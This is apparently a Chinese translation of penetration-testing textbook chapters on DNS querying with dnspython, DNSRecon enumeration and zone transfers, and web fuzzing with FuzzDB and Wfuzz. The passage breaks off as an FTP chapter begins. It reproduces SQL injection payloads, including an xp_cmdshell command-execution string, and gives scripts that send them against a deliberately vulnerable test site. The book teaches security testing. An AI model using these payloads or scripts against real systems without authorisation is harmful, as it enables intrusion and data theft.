**dnspython** (https://www.dnspython.org) 是一个为 Python 提供 DNS 工具包的库，它允许您通过进行查询在高级别上工作。它还允许低级访问，用于操作区域和记录的动态更新、消息和名称。

**dnspython** 模块提供了 `dns.resolver()` 方法，允许您从域名查找多个记录。该函数接受域名和记录类型作为参数。下面列出了一些记录类型：

- **AAAA 记录**：这是一个 IP 地址记录，用于查找连接到域名的计算机的 IP。它在概念上类似于 A 记录，但仅指定服务器的 IPv6 地址而不是 IP。
- **NS 记录**：名称服务器 (NS) 记录提供有关哪个服务器对给定域具有权威性的信息，即哪个服务器具有实际的 DNS 记录。一个域可以有多个 NS 记录，包括主名称服务器和备份名称服务器。
- **MX 记录**：MX 代表邮件交换器记录，是一种资源记录，指定负责代表域接受电子邮件的服务器。如果存在多个邮件服务器用于负载平衡和冗余，则它具有根据邮件优先级设置的优先级值。
- **SOA 记录**：SOA 代表起始授权机构，是一种资源记录类型，包含有关区域管理的信息，特别是与区域管理员定义的区域传输相关的信息。
- **CNAME 记录**：CNAME 代表规范名称记录，用于将域名映射为另一个域的别名。它始终指向另一个域，从不直接指向 IP。
- **TXT 记录**：这些记录包含域外源的文本信息。TXT 记录可用于各种目的，例如，Google 使用它们来验证域所有权并确保电子邮件安全。

此模块允许对 DNS 服务器执行记录查询操作。安装可以使用 Python 存储库完成，也可以从 https://github.com/rthalley/dnspython 存储库下载 GitHub 源代码并运行 setup.py install 文件。

最快的安装方式是使用 pip 仓库。你可以通过 `easy_install` 命令或 `pip` 命令来安装这个库：

```
$ pip install dnspython
```

该模块的主要包如下：

- import dns
- import dns.resolver

我们可以为特定域名获取的信息如下：

- **邮件服务器记录：** response_MX = dns.resolver.query('domain','MX')
- **名称服务器记录：** response_NS = dns.resolver.query('domain','NS')
- **IPV4 地址记录：** response_ipv4 = dns.resolver.query('domain','A')
- **IPV6 地址记录：** response_ipv6 = dns.resolver.query('domain','AAAA')

在下面的示例中，我们使用 `resolve()` 方法，通过 `dns.resolver` 子模块获取多个主机域名的 IP 地址列表。你可以在 `dnspython` 文件夹内的 `dns_resolver.py` 文件中找到以下代码：

```
import dns.resolver
hosts = ["python.org", "google.com", "microsoft.com"]
for host in hosts:
    print(host)
    ip = dns.resolver.resolve(host, "A")
    for i in ip:
        print(i)
```

对于每个域名，我们都会得到一个 IP 地址列表：

```
$ python dns_resolver.py
python.org
138.197.63.241
google.com
142.250.201.78
microsoft.com
20.81.111.85
20.103.85.33
20.53.203.50
20.112.52.29
20.84.181.62
```

我们还可以使用 `is_subdomain()` 方法检查一个域名是否是另一个域名的子域名，并使用 `is_superdomain()` 方法检查一个域名是否是另一个域名的父域名。父域名是其所有子域名的上级域名。你可以在 `dnspython` 文件夹内的 `check_domains.py` 文件中找到以下代码：

```
import argparse
import dns.name
def main(domain1, domain2):
    domain1 = dns.name.from_text(domain1)
    domain2 = dns.name.from_text(domain2)
    print("{} is subdomain of {}: {}".format(domain1, domain2,domain1.is_subdomain(domain2)))
    print("{} is superdomain of {}:{} ".format(domain1,domain2,domain1.is_superdomain(domain2)))
if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='Check 2 domains with dns Python')
    parser.add_argument('--domain1', action="store", dest="domain1", default='python.org')
    parser.add_argument('--domain2', action="store", dest="domain2", default='docs.python.org')
    given_args = parser.parse_args()
    domain1 = given_args.domain1
    domain2 = given_args.domain2
    main (domain1, domain2)
```

执行上述代码时，我们可以看到它返回 `python.org` 域名是 `mail.python.org` 的父域名：

```
$ python check_domains.py --domain1 python.org --domain2 mail.python.org
python.org. is subdomain of mail.python.org.: False
python.org. is superdomain of mail.python.org.:True
```

我们可以使用 `dns.reversename` 子模块和 `from_address()` 方法从 IP 地址获取域名：

```
>>> import dns.reversename
>>> domain = dns.reversename.from_address("ip_address")
```

我们可以使用 `dns.reversename` 子模块和 `to_address()` 方法从域名获取 IP 地址：

```
>>> import dns.reversename
>>> ip = dns.reversename.to_address("domain")
```

如果你想执行反向查找，可以使用前面提到的方法，如下例所示。你可以在 `dnspython` 文件夹内的 `DNSPython-reverse-lookup.py` 文件中找到以下代码：

```
import dns.reversename
domain = dns.reversename.from_address("45.55.99.72")
print(domain)
print(dns.reversename.to_address(domain))
```

在下面的示例中，我们将提取与所有记录（'A', 'AAAA', 'NS', 'SOA', 'MX', 'MF', 'MD', 'TXT', 'CNAME', 'PTR'）相关的信息。指针（PTR）记录将 IP 地址解析为域名。将 IP 地址转换为域名的过程在 DNS 中被称为 *反向查找*。

你可以在 `dnspython` 文件夹内的 `dns_python_records.py` 文件中找到以下代码：

```
import dns.resolver
def main(domain):
    records = ['A','AAAA','NS','SOA','MX','TXT','CNAME','PTR']
    for record in records:
        try:
            responses = dns.resolver.resolve(domain, record)
            print("\nRecord response ",record)
            print("-----------------------------------")
            for response in responses:
                print(response)
        except Exception as exception:
            print("Cannot resolve query for record",record)
            print("Error for obtaining record information:", exception)
if __name__ == '__main__':
    try:
        main('python.org')
    except KeyboardInterrupt:
        exit()
```

在前面的脚本中，我们使用 `resolve()` 方法从 `records` 列表中可用的多种记录获取响应。在 `main()` 方法中，我们传递了要提取信息的域名作为参数。以下输出可能因执行查询的位置不同而与用户获得的结果有所差异：

```
$ python dns_python_records.py
Record response  A
---------------------------------------
138.197.63.241
Cannot resolve query for record AAAA
Error for obtaining record information: The DNS response does not contain an answer to the question: python.org. IN AAAA

Record response  NS
---------------------------------------
ns-484.awsdns-60.com.
ns-981.awsdns-58.net.
ns-1134.awsdns-13.org.
ns-2046.awsdns-63.co.uk.

Record response  SOA
---------------------------------------
ns-2046.awsdns-63.co.uk. awsdns-hostmaster.amazon.com. 1 7200 900 1209600 86400

Record response  MX
---------------------------------------
50 mail.python.org.
Cannot resolve query for record TXT
Error for obtaining record information: The resolution lifetime expired after 5.402 seconds: Server 192.168.18.1 UDP port 53 answered ; Server 192.168.18.1 TCP port 53 answered The DNS operation timed out.; Server 192.168.18.1 UDP port 53 answered ; Server 192.168.18.1 TCP port 53 answered The DNS operation timed out.; Server 192.168.18.1 UDP port 53 answered ; Server 192.168.18.1 TCP port 53 answered The DNS operation timed out.
Cannot resolve query for record CNAME
Error for obtaining record information: The DNS response does not contain
an answer to the question: python.org. IN CNAME
Cannot resolve query for record PTR
Error for obtaining record information: The DNS response does not contain
an answer to the question: python.org. IN PTR
```

在前面脚本的输出中，我们可以看到如何从 `python.org` 域名获取信息。我们可以看到 IPv4 和 IPv6 地址、名称服务器以及邮件服务器的信息。

与 **dig** 或 **nslookup** 等其他 DNS 查询工具相比，DNSPython 的主要优势在于你可以从 Python 控制查询结果，然后这些信息可以在脚本中用于其他目的。

## DNSRecon

DNSRecon (https://github.com/darkoperator/dnsrecon) 是一个用 Python 编写的 DNS 扫描和枚举工具，它允许你执行不同的任务，例如对定义的域名进行标准记录枚举（A、NS、SOA 和 MX）、对定义的域名进行顶级域名扩展、对定义的所有 NS 记录进行区域传输，以及对 IP 地址范围进行反向查找（提供起始和结束 IP 地址）。

该脚本检查所有 DNS 记录，这对于安全研究人员在各种记录（如 SOA、NS、TXT、SVR、SPF 等）上进行 DNS 枚举非常有用。

要安装该工具的依赖项，我们可以使用以下命令：

```
$ pip3 install -r requirements.txt --no-warn-script-location
$ python dnsrecon.py -h
usage: dnsrecon.py [-h] [-d DOMAIN] [-n NS_SERVER] [-r RANGE] [-D
                   DICTIONARY] [-f] [-a] [-s] [-b] [-y] [-k] [-w] [-z] [--threads THREADS]
                   [--lifetime LIFETIME] [--tcp] [--db DB] [-x XML] [-c
                   CSV] [-j JSON] [--iw] [--disable_check_recursion]
                   [--disable_check_bindversion] [-V] [-v] [-t TYPE]

optional arguments:
  -h, --help            show this help message and exit
  -d DOMAIN, --domain DOMAIN
                        Target domain.
  -n NS_SERVER, --name_server NS_SERVER
```

## 使用的域名服务器。如果未指定，将使用目标的 SOA 记录。可以使用逗号分隔的列表指定多个服务器。

- `-R RANGE, --range RANGE`
  用于反向查找暴力破解的 IP 范围，格式为（起始-结束）或（范围/位掩码）。

- `-D DICTIONARY, --dictionary DICTIONARY`
  用于暴力破解的子域名和主机名字典文件。

- `-f`
  在保存记录时，过滤掉暴力破解域名查找中解析到通配符定义的 IP 地址的记录。

- `-a`
  在标准枚举中执行 AXFR（区域传输）。

- `-s`
  在标准枚举中，对 SPF 记录中的 IPv4 范围执行反向查找。

- `-b`
  在标准枚举中执行 Bing 枚举。

- `-y`
  在标准枚举中执行 Yandex 枚举。

- `-k`
  在标准枚举中执行 crt.sh 枚举。

- `-w`
  在执行标准枚举时，执行深度 Whois 记录分析，并对通过 Whois 发现的 IP 范围进行反向查找。

- `-z`
  在标准枚举中执行 DNSSEC 区域遍历。

- `--threads THREADS`
  在反向查找、正向查找、暴力破解和 SRV 记录枚举中使用的线程数。

- `--lifetime LIFETIME`
  等待服务器响应查询的时间。默认值为 3.0。

- `--tcp`
  使用 TCP 协议进行查询。

- `--db DB`
  用于保存发现记录的 SQLite 3 文件。

- `-x XML, --xml XML`
  用于保存发现记录的 XML 文件。

- `-c CSV, --csv CSV`
  将输出保存到逗号分隔值文件。

- `-j JSON, --json JSON`
  将输出保存到 JSON 文件。

- `--iw`
  即使发现通配符记录，也继续对域名进行暴力破解。

- `--disable_check_recursion`
  禁用对名称服务器递归查询的检查。

- `--disable_check_bindversion`
  禁用对名称服务器 BIND 版本的检查。

- `-V, --version`
  显示 DNSrecon 版本。

- `-v, --verbose`
  启用详细输出。

- `-t TYPE, --type TYPE`
  要执行的枚举类型。
  可能的类型：
  - `std`：SOA、NS、A、AAAA、MX 和 SRV 记录。
  - `rvl`：对给定的 CIDR 或 IP 范围进行反向查找。
  - `brt`：使用给定的字典对域名和主机进行暴力破解。
  - `srv`：SRV 记录。
  - `axfr`：测试所有 NS 服务器的区域传输。
  - `bing`：执行 Bing 搜索以查找子域名和主机。
  - `yand`：执行 Yandex 搜索以查找子域名和主机。
  - `crt`：执行 crt.sh 搜索以查找子域名和主机。
  - `snoop`：对给定域名的所有 NS 服务器执行缓存窥探，使用包含域名的文件（通过 -D 选项提供）进行测试。
  - `tld`：移除给定域名的顶级域，并针对 IANA 注册的所有顶级域进行测试。
  - `zonewalk`：使用 NSEC 记录执行 DNSSEC 区域遍历。

使用 **DNSRecon** 最简单的方法是使用 -d 选项定义测试目标域名。如果未指定 -n 选项或要使用的名称服务器，则将使用目标的 SOA 记录：

```
$ dnsrecon -d <domain>
$ python dnsrecon.py -d www.python.org
[*] std: Performing General Enumeration against: www.python.org...
[-] DNSSEC is not configured for www.python.org
[*] SOA ns1.fastly.net 23.235.32.32
[*] CNAME www.python.org dualstack.python.map.fastly.net
[*] A dualstack.python.map.fastly.net 151.101.132.223
[*] CNAME www.python.org dualstack.python.map.fastly.net
[*] AAAA dualstack.python.map.fastly.net 2a04:4e42:1f::223
[*] Enumerating SRV Records
[-] No SRV Records Found for www.python.org
$ python dnsrecon.py -d www.python.com -t zonewalk
[*] Performing NSEC Zone Walk for www.python.com
[*] Getting SOA record for www.python.com
[-] This zone appears to be misconfigured, no SOA record found.
[*] A www.python.com 3.96.23.237
[+] 1 records found
```

获得名称服务器后，可以执行暴力枚举。在主要选项中，我们可以重点介绍：

- `-n` 选项定义要使用的域名服务器。
- `-D` 选项定义用于暴力破解的子域名或主机名字典文件。
- `-t brt` 选项指定要执行的枚举类型 – brt 表示使用定义的字典对域名和主机进行暴力破解：

```
$ dnsrecon -d <domain> -n <dns> -D <dictionary> -t brt
```

在以下命令中，我们使用 zonetransfer.me 域名，其名称服务器允许成功的区域传输：

```
$ python dnsrecon.py -d zonetransfer.me -t axfr
[*] Checking for Zone Transfer for zonetransfer.me name servers
[*] Resolving SOA Record
[+] SOA nsztm1.digi.ninja 81.4.108.41
[*] Resolving NS Records
[*] NS Servers found:
[+] NS nsztm1.digi.ninja 81.4.108.41
[+] NS nsztm2.digi.ninja 34.225.33.2
[*] Removing any duplicate NS server IP Addresses...
[*]
[*] Trying NS server 34.225.33.2
[+] 34.225.33.2 Has port 53 TCP Open
[+] Zone Transfer was successful!!
```

此脚本还利用搜索引擎 dorks 来获取子域名：

- **bing**：执行 Bing 搜索以查找子域名和主机。
- **yand**：执行 Yandex 搜索以查找子域名和主机。
- **crt**：执行 crt.sh 搜索以查找子域名和主机：

```
$ dnsrecon -d <domain> -t bing
$ dnsrecon -d <domain> -t yand
$ dnsrecon -d <domain> -t crt
```

现在您已经了解了如何从特定域名获取 DNS 记录信息的基础知识，接下来让我们学习如何通过模糊测试过程获取 Web 应用程序中易受攻击者攻击的 URL 和地址。

## 通过模糊测试获取服务器中的易受攻击地址

在本节中，我们将学习模糊测试过程，以及如何将此实践与 Python 项目结合使用，以获取易受攻击者攻击的 URL 和地址。

## 模糊测试过程

**模糊器**是一个程序，其中包含一个文件，该文件包含针对特定应用程序或服务器的预测 URL。基本上，我们对每个预测 URL 发起请求，如果我们看到响应成功，这意味着我们找到了一个非公开或隐藏的 URL，但稍后我们将查看是否可以访问它。

与大多数可利用的条件一样，模糊测试过程仅对那些未正确清理输入或处理超出其处理能力数据的系统有用。通常，模糊测试过程包括以下阶段：

1.  **识别目标**：要对应用程序进行模糊测试，我们必须识别目标应用程序。
2.  **识别输入**：漏洞的存在是因为目标应用程序接受格式错误的输入并在未清理的情况下处理它。
3.  **创建模糊数据**：获取所有输入参数后，我们必须创建无效的输入数据发送到目标应用程序。
4.  **模糊测试**：创建模糊数据后，我们必须将其发送到目标应用程序。我们可以在调用服务时使用模糊数据来监控异常。
5.  **确定可利用性**：模糊测试后，我们必须检查具有意外行为或返回堆栈跟踪的输入。

## Web 模糊测试

Web 模糊测试是一种用于发现常见 Web 漏洞的技术，例如注入漏洞、XSS、管理面板搜索等。

此技术包括向我们正在攻击的 URL 发送随机数据。例如，一个 URL 为 testphp.vulnweb.com 的网页。当我们浏览页面时，我们意识到我们访问了 URL 中的不同路径，例如：

- http://testphp.vulnweb.com/index.php
- http://testphp.vulnweb.com/login.php

我们寻找管理面板的方法之一是随机尝试：

- http://testphp.vulnweb.com/panel
- http://testphp.vulnweb.com/admin
- http://testphp.vulnweb.com/paneladmin

您可以尝试之前的链接，直到找到 HTTP 200 OK 响应代码。手动测试每种可能的组合是一个完全不可行的选项。但是，使用组合以及默认配置的文件和文件夹来自动化此过程，似乎更可行一些。Web 模糊测试正是这种自动化。

Web 模糊器是一种工具，允许您测试网站上哪些路由是活动的，哪些不是。它通过测试随机 URL 并向它们发送信号以查看它们是否工作来实现这一点。因此，在审计过程中，识别哪些 URL 地址是活动的及其内容是什么至关重要。Web 模糊器识别这些路由的方式是通过自动化方式测试随机路由。

对于 Web 应用程序，可以对 POST 和 GET 参数、标头和 Cookie 进行模糊测试。模糊测试的主要目标之一是寻找异常行为。这种行为可能以多种方式表现出来：

- Web 服务器响应错误
- 响应长度变化
- 应用程序逻辑错误
- 响应标头变化
- 响应时间增加

## 理解与使用 FuzzDB 项目

FuzzDB 是一个项目，我们可以在其中找到一系列文件夹，这些文件夹包含了在多次渗透测试（主要是在 Web 环境中）中收集到的已知攻击模式：

https://github.com/fuzzdb-project/fuzzdb

FuzzDB 的类别被划分到不同的目录中，这些目录包含可预测的资源定位模式，即能够通过恶意载荷或易受攻击的路由来检测漏洞的模式：

![](img/94718076aff7986b25e38f5571b77c9e_264_0.png)

该项目为测试服务器和 Web 应用程序中的漏洞提供了资源。我们可以利用这个项目做的一件事是，通过暴力破解方法来辅助识别 Web 应用程序中的漏洞。该项目的目标之一是方便 Web 应用程序的测试。项目提供了针对特定用例测试 Web 应用程序的文件。

我们可以构建自己的模糊测试器，利用 FuzzDB 项目来识别可预测的 URL。MyFuzzer 是一个基于 FuzzDB 项目的渗透测试脚本，用于收集目标信息。你可以在 myFuzzer 文件夹内的 MyFuzzer.py 文件中找到以下代码：

```python
import re
import requests
import sys
import os
import argparse
import time
import optparse

def main():
    pars = optparse.OptionParser(description="[*] Discover hidden files and directories")
    pars.add_option('-u', '--url',action="store", dest="url",
    type="string", help=" URL of the Target",default=None)
    pars.add_option('-w', '--wordlist',action="store", type="string",
    dest="wordlist", help="Custom wordlist",default=None)
    opts, args = pars.parse_args()
    if not opts.url:
        print("usage : python myFuzzer.py -h")
    if opts.wordlist:
        if not os.path.isfile(str(opts.wordlist)):
            print("[!] Please checkout your Custom wordlist path")
            sys.exit(0)
    fuzz(opts.url,opts.wordlist)

def ok_results(results):
    print("200 Ok results")
    print("----------------")
    for result in results:
        print("[+] -[200] -"+result)

def fuzz(url,CustomWordlist):
    results = []
    if CustomWordlist :
        words = [w.strip() for w in open(str(CustomWordlist), "rb").readlines()]
    else :
        words = [w.strip() for w in open(wordlists["dict"], "rb").readlines()]
    try:
        if not url.startswith('http://'):
            url ="http://"+url
        for paths in words:
            paths = paths.decode()
            if not paths.startswith('/'):
                paths = "/"+paths
            fullPath = url+paths
            print(fullPath)
            response = requests.get(fullPath)
            code = str(response.status_code)
            print("[+] [{time}] - [{code}] - [{paths}] -> {fullPath}".format(time=time.strftime("%H:%M:%S"),code=code,paths=paths,fullPath=fullPath))
            if code == "200":
                results.append(fullPath)
        ok_results(results)
    except Exception as e:
        print("ERROR =>",e)

if __name__ == '__main__':
    try:
        main()
    except KeyboardInterrupt as err:
        sys.exit(0)
```

执行上述脚本时，我们可以使用自定义的字典文件来启动一个模糊测试过程：

```
$ python myFuzzer.py -u testasp.vulnweb.com -w fuzzdb/discovery/predictable-filepaths/login-file-locations/windows-asp.txt
200 Ok results
-----------------
[+] -[200] -http://testasp.vulnweb.com/login.asp
[+] -[200] -http://testasp.vulnweb.com/login.asp
[+] -[200] -http://testasp.vulnweb.com/logout.asp
```

在上面命令的输出中，我们看到了那些对我们正在分析的域名返回了 200 OK 响应代码的 URL。

## 使用 FuzzDB 项目识别可预测的登录页面

我们可以构建一个脚本，该脚本针对我们正在分析的 URL，允许我们测试每个登录路由的连接，如果请求返回 200 代码，则意味着在服务器上找到了登录页面。

使用以下脚本，我们可以获取可预测的 URL，例如 login、admin 和 administrator。对于域名 + 可预测 URL 的每种组合，我们都在验证返回的状态代码。你可以在 fuzzdb 文件夹内的 fuzzdb_login_page.py 文件中找到以下代码：

```python
import requests

logins = []
with open('Logins.txt', 'r') as filehandle:
    for line in filehandle:
        login = line[:-1]
        logins.append(login)

domain = "http://testphp.vulnweb.com"
for login in logins:
    print("Checking... "+ domain + login)
    response = requests.get(domain + login)
    if response.status_code == 200:
        print("Login resource detected: " +login)
```

在前面的脚本中，我们使用了位于以下 GitHub 仓库中的 Logins.txt 文件：https://github.com/fuzzdb-project/fuzzdb/blob/master/discovery/predictable-filepaths/login-file-locations/Logins.txt

这可能是前面脚本的输出，我们可以看到 admin 页面资源是如何在 http://testphp.vulnweb.com 域名的根文件夹下被检测到的：

```
$ python fuzzdb_login_page.py
Checking... http://testphp.vulnweb.com/admin
Login Resource detected: /admin
Checking... http://testphp.vulnweb.com/Admin
Checking... http://testphp.vulnweb.com/admin.asp
Checking... http://testphp.vulnweb.com/admin.aspx
...
```

我们可以看到，对于文件中的每个字符串，它都有能力测试我们正在分析的域名中是否存在特定的登录页面。

## 使用 FuzzDB 项目发现 SQL 注入

与我们之前分析的方式类似，我们可以构建一个脚本，针对我们正在分析的网站，使用一个提供字符串列表的文件来测试其是否发现 SQL 注入，这些字符串可用于测试此类漏洞。

在该项目的 GitHub 仓库中，我们可以看到一些文件取决于我们正在测试的 SQL 攻击和数据库类型：

| 文件 | 提交信息 | 时间 |
|---|---|---|
| GenericBlind.txt | Removed PGSQL per Issue #2 | 3 years ago |
| Generic_SQLI.txt | Fix #144 | 4 years ago |
| MSSQL.txt | Added a numeric check | 16 months ago |
| MSSQL_blind.txt | Fix #144 | 4 years ago |
| MySQL.txt | Fix #144 | 4 years ago |
| MySQL_MSSQL.txt | Fix #144 | 4 years ago |
| README.md | Typo | 5 years ago |
| oracle.txt | Fix #144 | 4 years ago |
| xplatform.txt | Fix #144 | 4 years ago |

图 6.14：用于测试数据库注入的文件

例如，我们可以找到一个特定的文件来测试 MySQL 数据库中的 SQL 注入：
https://github.com/fuzzdb-project/fuzzdb/blob/master/attack/sql-injection/detect/MSSQL.txt

在前面仓库中找到的 MSSQL.txt 文件中，我们可以看到所有可用的攻击向量，用于发现 SQL 注入漏洞：

```
; --
'; --
'); --
'; exec master..xp_cmdshell 'ping 10.10.1.2'--
' grant connect to name; grant resource to name; --
' or 1=1 --
' union (select @@version) --
' union (select NULL, (select @@version)) --
' union (select NULL, NULL, (select @@version)) --
' union (select NULL, NULL, NULL, (select @@version)) --
' union (select NULL, NULL, NULL, NULL, (select @@version)) --
' union (select NULL, NULL, NULL, NULL, NULL, (select @@version)) --
```

> 该项目的 GitHub 仓库，https://github.com/fuzzdb-project/fuzzdb/tree/master/attack/sql-injection/detect，包含许多用于检测 SQL 注入变体的文件。例如，我们可以找到 GenericBlind.txt 文件，其中包含与 SQL 注入相关的其他字符串，你可以在许多支持其他数据库的 Web 应用程序中进行测试。

你可以在 fuzzdb 文件夹内的 fuzzdb_sql_injection.py 文件中找到以下代码：

```python
import requests

domain = "http://testphp.vulnweb.com/listproducts.php?cat="
mysql_attacks = []
with open('MSSQL.txt', 'r') as filehandle:
    for line in filehandle:
        attack = line[:-1]
        mysql_attacks.append(attack)

for attack in mysql_attacks:
    print("Testing... "+ domain + attack)
    response = requests.get(domain + attack)
    if "mysql" in response.text.lower():
        print("Injectable MySQL detected")
        print("Attack string: "+attack)
```

这可能是前面脚本的输出，我们可以看到 listproducts.php 页面容易受到许多 SQL 注入攻击：

```
$ python fuzzdb_sql_injection.py
Testing... http://testphp.vulnweb.com/listproducts.php?cat=; --
Injectable MySQL detected
Attack string: ; --
Testing... http://testphp.vulnweb.com/listproducts.php?cat='; --
Injectable MySQL detected
Attack string: '; --
Testing... http://testphp.vulnweb.com/listproducts.php?cat='); --
Injectable MySQL detected
...
```

我们可以看到，对于位于MSSQL.txt文件中的每个字符串攻击，它都有能力测试我们正在分析的域名中是否存在SQL注入漏洞。使用fuzzdb项目为测试服务器和Web应用程序中的漏洞提供了资源。

## Wfuzz

Wfuzz (https://pypi.org/project/wfuzz) 是一个可以像任何其他Python包一样安装的工具，使用以下命令：

```
$ pip install wfuzz
```

其基本用法简化为以下参数：

```
Usage:  wfuzz [options] -z payload,params <url>
```

该工具最常用的参数是：

-   - c：以不同颜色显示服务器返回的不同HTTP状态码。
-   - R depth：如果我们想在目录搜索中添加递归，使用此参数可以定义递归级别，例如 -R 1
-   - hc xxx：其中xxx是一个HTTP状态码。使用此参数，我们指示不显示所有带有错误码xxx的输出。
-   - hs regex：不显示包含与正则表达式匹配的字符串的响应。
-   - ss regex：仅显示包含与正则表达式匹配的字符串的响应。

使用以下命令，我们将测试PHP.txt文件中包含的所有单词，将它们替换到URL中出现FUZZ的位置。使用参数 -hc 404，我们将丢弃服务器返回的所有HTTP 404状态码的响应：

```
$ wfuzz -c -z file,/chapter6/myFuzzer/fuzzdb/discovery/predictable-filepaths/php/PHP.txt --hc 404 http://testphp.vulnweb.com/FUZZ
*************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                  *
*************************************************

Target: http://testphp.vulnweb.com/FUZZ
Total requests: 30
==================================================================
ID           Response   Lines   Word      Chars     Payload
==================================================================
000000023:  200      119 L      432 W      5523 Ch    "/login.php"
Total time: 0.765058
Processed Requests: 30
Filtered Requests: 29
Requests/sec.: 39.21267
```

在执行上述命令时，我们看到在0.76秒内发出了30个请求，并找到了一个名为login.php的PHP文件。

## 总结

在本章中，我们学习了允许我们提取服务器公开暴露信息的不同模块。我们首先讨论了用于从服务器提取信息的主要OSINT工具，并查看了SpiderFoot等特定工具的细节。接着是dnspython模块，我们用它从特定域名提取DNS记录。最后，我们学习了模糊测试过程，并使用FuzzDB项目测试服务器中的漏洞。

我们讨论的工具以及你从服务器提取的信息，将对我们渗透测试或审计过程的后续阶段有所帮助。

在下一章中，我们将探索与FTP、SSH和SNMP服务器交互的Python编程包。

## 问题

在结束之际，这里有一系列问题供你测试对本章材料的掌握程度。你可以在附录的评估部分找到答案：

1.  在SpiderFoot中可以配置哪些第三方平台来从外部服务提取信息？
2.  可以使用哪种技术从域名获取可预测的URL？
3.  使用DNSPython模块获取名称服务器记录时，应该调用哪个方法并传递哪些参数？
4.  哪个项目包含在各种Web应用程序渗透测试中收集的已知攻击模式的文件和文件夹？
5.  可以使用哪个模块结合FuzzDB项目来检测SQL注入类型的漏洞？

## 延伸阅读

在以下链接中，你可以找到关于提及的工具以及与从Web服务器提取信息相关的其他工具的更多信息：

-   Python DNS模块：http://www.dnspython.org
-   FuzzDB项目：https://github.com/fuzzdb-project/fuzzdb
-   Wfuzz：https://github.com/xmendez/wfuzz 是一个Web应用程序安全模糊测试工具，你可以从命令行或通过编程方式使用它。
-   Dirhunt：https://github.com/Nekmo/dirhunt 是一个针对网站目录搜索和分析优化的网络爬虫——我们可以使用此工具在不遵循暴力破解过程的情况下查找Web目录。

## 加入我们的Discord社区

加入我们社区的Discord空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_272_0.png)

# 7 与FTP、SFTP和SSH服务器交互

在本章中，我们将学习允许我们与FTP、SFTP和SSH服务器交互的模块。这些模块将使连接到不同类型的服务器变得更加容易，同时执行与这些服务器上运行的服务安全相关的测试。

作为本章的一部分，我们将探索网络中的计算机如何相互交互，以及它们如何通过Python脚本和模块（如 **ftplib**、**paramiko** 和 **pysftp**）访问一些服务。最后，我们将使用 **ssh-audit** 和 **Rebex SSH check** 工具检查SSH服务器的安全性。

本章将涵盖以下主题：

-   连接到FTP服务器
-   使用Python构建匿名FTP扫描器
-   使用paramiko和pysftp模块连接到SSH和SFTP服务器
-   使用paramiko模块实现SSH服务器
-   使用ssh-audit和Rebex SSH check工具检查SSH服务器的安全性

## 技术要求

为了充分利用本章内容，你需要在本地机器上安装Python发行版，并具备一些关于HTTP协议的基础知识。我们将使用Python 3.10版本，可从 https://www.python.org/downloads 获取。

本章的示例和源代码可在GitHub仓库 https://github.com/PacktPublishing/Python-for-Security-and-Networking 中找到。

查看以下视频以查看实际代码：https://packt.link/Chapter07。

## 连接到FTP服务器

那么，让我们开始吧。在本节中，你将学习FTP协议以及如何使用 **ftplib** 连接到FTP服务器、传输文件，并实现暴力破解过程以获取FTP用户凭证。

## FTP协议

FTP是一种明文协议，用于在系统之间传输数据，使用 **传输控制协议（TCP）** 的21端口，允许客户端和服务器之间交换文件。FTP是一种非常常见的文件传输协议，主要用于人们将文件从本地工作站传输到远程服务器。

该协议的设计使得客户端和服务器无需使用相同的操作系统即可在它们之间传输文件。这意味着任何客户端和任何FTP服务器都可以使用不同的操作系统，通过协议中描述的操作和命令来移动文件。

该协议专注于为客户端和服务器提供可接受的文件传输速度，但它没有考虑更重要的概念，例如安全性。该协议的缺点是信息以明文形式传输，包括客户端在服务器上进行身份验证时的访问凭证。

现在我们已经了解了FTP协议，让我们理解如何使用Python ftplib模块连接到它。

## 使用Python ftplib模块

ftplib是一个原生的Python模块，允许连接到FTP服务器并在这些服务器上执行命令。它旨在用几行代码创建FTP客户端并执行服务器管理任务。要了解更多关于ftplib模块的信息，你可以查阅官方文档：https://docs.python.org/3.10/library/ftplib.html。

该模块提供的主要功能之一是客户端和服务器之间的文件传输。让我们了解这种传输是如何进行的。

## 使用FTP传输文件

ftplib可用于在远程机器之间传输文件。FTP类的构造方法定义在`__init__()`方法中，该方法接受主机、用户名和密码作为参数来连接服务器。

我们可以通过多种方式连接FTP服务器。第一种是使用`connect()`方法，其参数如下：

```
connect(self, host='', port=0, timeout=-999, source_address=None)
    连接到主机。参数如下：
    - host：要连接的主机名（字符串，默认为上一个主机）
    - port：要连接的端口（整数，默认为上一个端口）
    - timeout：为FTP套接字设置的超时时间
    - source_address：一个二元组（主机，端口），用于套接字在连接前绑定为其源地址。
```

第二种是通过FTP类构造函数。`FTP()`类接受三个参数：远程服务器、用户名和该用户的密码。在下面的示例中，我们将连接到一个FTP服务器，从`ftp.be.debian.org`服务器下载一个二进制文件。在下面的脚本中，我们可以看到如何连接到匿名FTP服务器并在没有用户名和密码的情况下下载二进制文件。

你可以在GitHub仓库`ftplib`文件夹中的`ftp_download_file.py`文件中找到以下代码：

```python
#!/usr/bin/env python3
import ftplib
FTP_SERVER_URL = 'ftp.be.debian.org'
DOWNLOAD_DIR_PATH = 'www.kernel.org/pub/linux/kernel/v6.x/'
DOWNLOAD_FILE_NAME = 'ChangeLog-6.0'
def ftp_file_download(server, username):
    ftp_client = ftplib.FTP(server, username)
    ftp_client.cwd(DOWNLOAD_DIR_PATH)
    try:
        with open(DOWNLOAD_FILE_NAME, 'wb') as file_handler:
            ftp_cmd = 'RETR %s' %DOWNLOAD_FILE_NAME
            ftp_client.retrbinary(ftp_cmd, file_handler.write)
            ftp_client.quit()
    except Exception as exception:
        print('File could not be downloaded:', exception)
if __name__ == '__main__':
    ftp_file_download(server=FTP_SERVER_URL, username='anonymous')
```

在前面的代码中，我们使用FTP构造函数打开一个FTP连接，将服务器和用户名作为参数传递。使用`dir()`方法，我们列出`DOWNLOAD_DIR_PATH`常量中指定目录的文件。最后，我们使用`retrbinary()`方法下载`DOWNLOAD_FILE_NAME`常量中指定的文件。

从FTP服务器下载文件的另一种方法是使用`retrlines()`方法，该方法接受要执行的FTP命令作为参数。例如，`LIST`是协议定义的命令，以及其他也可以应用于此函数的命令，如`RETR`、`NLST`或`MLSD`。你可以在RFC 959文档中找到有关支持命令的更多信息，网址为https://www.rfc-editor.org/rfc/rfc959.html。

`retrlines()`方法的第二个参数是一个回调函数，它在接收到的每一行数据时被调用。你可以在GitHub仓库`ftplib`文件夹中的`get_ftp_file.py`文件中找到以下代码：

```python
